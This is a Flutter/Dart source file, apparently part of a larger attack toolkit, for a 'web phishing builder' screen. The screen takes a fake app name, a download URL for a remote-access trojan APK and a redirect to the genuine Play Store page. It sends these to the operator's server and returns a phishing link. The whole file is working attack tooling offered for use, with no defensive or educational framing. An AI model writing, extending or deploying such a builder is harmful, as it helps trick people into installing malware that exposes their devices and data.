// apk_phishing_page.dart — HAND-DRAWN SKETCHBOOK EDITION
// ═══════════════════════════════════════════════════════════════════════════
// Redesain 1:1 dengan bahasa desain landing.dart (Hand-Drawn Clean Anime).
// Logika generate link phishing ke server tidak berubah.
// ═══════════════════════════════════════════════════════════════════════════
import 'dart:convert';
import 'package:flutter/material.dart';
import 'package:http/http.dart' as http;
import 'package:url_launcher/url_launcher.dart';

import 'sketchbook.dart';
import 'urlpanel/constants.dart';

class ApkPhishingPage extends StatefulWidget {
  final String sessionKey;
  const ApkPhishingPage({super.key, required this.sessionKey});

  @override
  State<ApkPhishingPage> createState() => _ApkPhishingPageState();
}

class _ApkPhishingPageState extends State<ApkPhishingPage> {
  final TextEditingController _appNameCtrl = TextEditingController();
  final TextEditingController _apkUrlCtrl = TextEditingController();
  final TextEditingController _redirectCtrl = TextEditingController();

  bool _isLoading = false;
  String? _resultUrl;
  String? _errorMessage;

  Future<void> _generatePhising() async {
    final appName = _appNameCtrl.text.trim();
    final apkUrl = _apkUrlCtrl.text.trim();
    final redirectUrl = _redirectCtrl.text.trim();

    if (appName.isEmpty || apkUrl.isEmpty || redirectUrl.isEmpty) {
      setState(() => _errorMessage = 'Semua kolom wajib diisi!');
      return;
    }

    setState(() {
      _isLoading = true;
      _errorMessage = null;
      _resultUrl = null;
    });

    try {
      final res = await http.post(
        Uri.parse('$kServerBaseUrl/tools/create-apk-phising'),
        headers: {'Content-Type': 'application/json'},
        body: jsonEncode({
          'key': widget.sessionKey,
          'appName': appName,
          'apkUrl': apkUrl,
          'redirectUrl': redirectUrl,
        }),
      );

      final data = jsonDecode(res.body);
      if (data['valid'] == true) {
        setState(() => _resultUrl = data['url']);
      } else {
        setState(() => _errorMessage = data['message'] ?? 'Gagal membuat link.');
      }
    } catch (e) {
      setState(() => _errorMessage = 'Koneksi error: ${e.toString()}');
    } finally {
      if (mounted) setState(() => _isLoading = false);
    }
  }

  @override
  Widget build(BuildContext context) {
    return SketchScaffold(
      title: 'WEB PHISHING BUILDER',
      body: SingleChildScrollView(
        physics: const BouncingScrollPhysics(),
        padding: const EdgeInsets.fromLTRB(16, 16, 16, 32),
        child: Column(
          crossAxisAlignment: CrossAxisAlignment.start,
          children: [
            // ─── PERINGATAN ROLE ──────────────────────────────────────────
            SketchCard(
              padding: const EdgeInsets.all(12),
              color: Sk.coral,
              borderWidth: 2.6,
              dotGrid: false,
              child: const Row(
                children: [
                  Icon(Icons.warning_amber_rounded, color: Sk.paperSolid),
                  SizedBox(width: 8),
                  Expanded(
                    child: Text(
                      'FITUR INI HANYA UNTUK ROLE DEV, HIGHOWNER, DAN OWNER.',
                      style: TextStyle(
                        color: Sk.paperSolid,
                        fontSize: 10.5,
                        fontWeight: FontWeight.w700,
                        fontFamily: 'ShareTechMono',
                        height: 1.4,
                      ),
                    ),
                  ),
                ],
              ),
            ),
            const SizedBox(height: 22),

            // ─── FORM BUILDER ────────────────────────────────────────────
            SketchCard(
              padding: const EdgeInsets.all(18),
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  _buildLabel('1. NAMA APLIKASI (PALSU)'),
                  const SizedBox(height: 7),
                  SketchField(
                    controller: _appNameCtrl,
                    hint: 'Contoh: CapCut Premium',
                    icon: Icons.smart_toy_rounded,
                  ),
                  const SizedBox(height: 16),
                  _buildLabel('2. LINK APK RAT (DOWNLOAD TARGET)'),
                  const SizedBox(height: 7),
                  SketchField(
                    controller: _apkUrlCtrl,
                    hint: 'https://link-download-apk-anda.com/app.apk',
                    icon: Icons.link_rounded,
                    keyboard: TextInputType.url,
                  ),
                  const SizedBox(height: 16),
                  _buildLabel('3. URL REDIRECT (SETELAH INSTALL)'),
                  const SizedBox(height: 7),
                  SketchField(
                    controller: _redirectCtrl,
                    hint: 'https://play.google.com/store/apps/details?id=com.capcut',
                    icon: Icons.open_in_browser_rounded,
                    keyboard: TextInputType.url,
                  ),
                ],
              ),
            ),

            const SizedBox(height: 22),

            // ─── TOMBOL GENERATE ─────────────────────────────────────────
            _isLoading
                ? SketchCard(
                    padding: const EdgeInsets.symmetric(vertical: 16),
                    dotGrid: false,
                    child: const Center(
                      child: SizedBox(
                        width: 26,
                        height: 26,
                        child: CircularProgressIndicator(
                          color: Sk.ink,
                          strokeWidth: 3,
                        ),
                      ),
                    ),
                  )
                : SketchButton(
                    bg: Sk.blueSoft,
                    icon: Icons.auto_fix_high_rounded,
                    label: 'GENERATE LINK',
                    onTap: _generatePhising,
                  ),
            const SizedBox(height: 22),

            // ─── PESAN ERROR ─────────────────────────────────────────────
            if (_errorMessage != null)
              SketchCard(
                padding: const EdgeInsets.all(14),
                borderWidth: 2.6,
                shadowColor: Sk.coral,
                child: Row(
                  crossAxisAlignment: CrossAxisAlignment.start,
                  children: [
                    const Icon(Icons.error_outline_rounded,
                        color: Sk.coral, size: 20),
                    const SizedBox(width: 10),
                    Expanded(
                      child: Text(
                        _errorMessage!,
                        style: skBody(13, color: Sk.inkSoft, height: 1.4),
                      ),
                    ),
                  ],
                ),
              ),

            // ─── HASIL LINK ──────────────────────────────────────────────
            if (_resultUrl != null)
              SketchCard(
                padding: const EdgeInsets.all(16),
                shadowColor: Sk.green,
                child: Column(
                  crossAxisAlignment: CrossAxisAlignment.start,
                  children: [
                    Row(
                      children: [
                        const Icon(Icons.check_circle_rounded,
                            color: Sk.ink, size: 18),
                        const SizedBox(width: 7),
                        Text('LINK BERHASIL DIBUAT!', style: skTitle(13.5)),
                      ],
                    ),
                    const SizedBox(height: 12),
                    SelectableText(
                      _resultUrl!,
                      style: skMono(11.5, weight: FontWeight.w700, height: 1.5),
                    ),
                    const SizedBox(height: 14),
                    SketchButton(
                      bg: Sk.green,
                      icon: Icons.open_in_new_rounded,
                      label: 'BUKA LINK',
                      fontSize: 12.5,
                      onTap: () => launchUrl(Uri.parse(_resultUrl!)),
                    ),
                  ],
                ),
              ),
          ],
        ),
      ),
    );
  }

  Widget _buildLabel(String text) {
    return Text(text, style: skTitle(12.5, color: Sk.inkSoft, height: 1.3));
  }
}
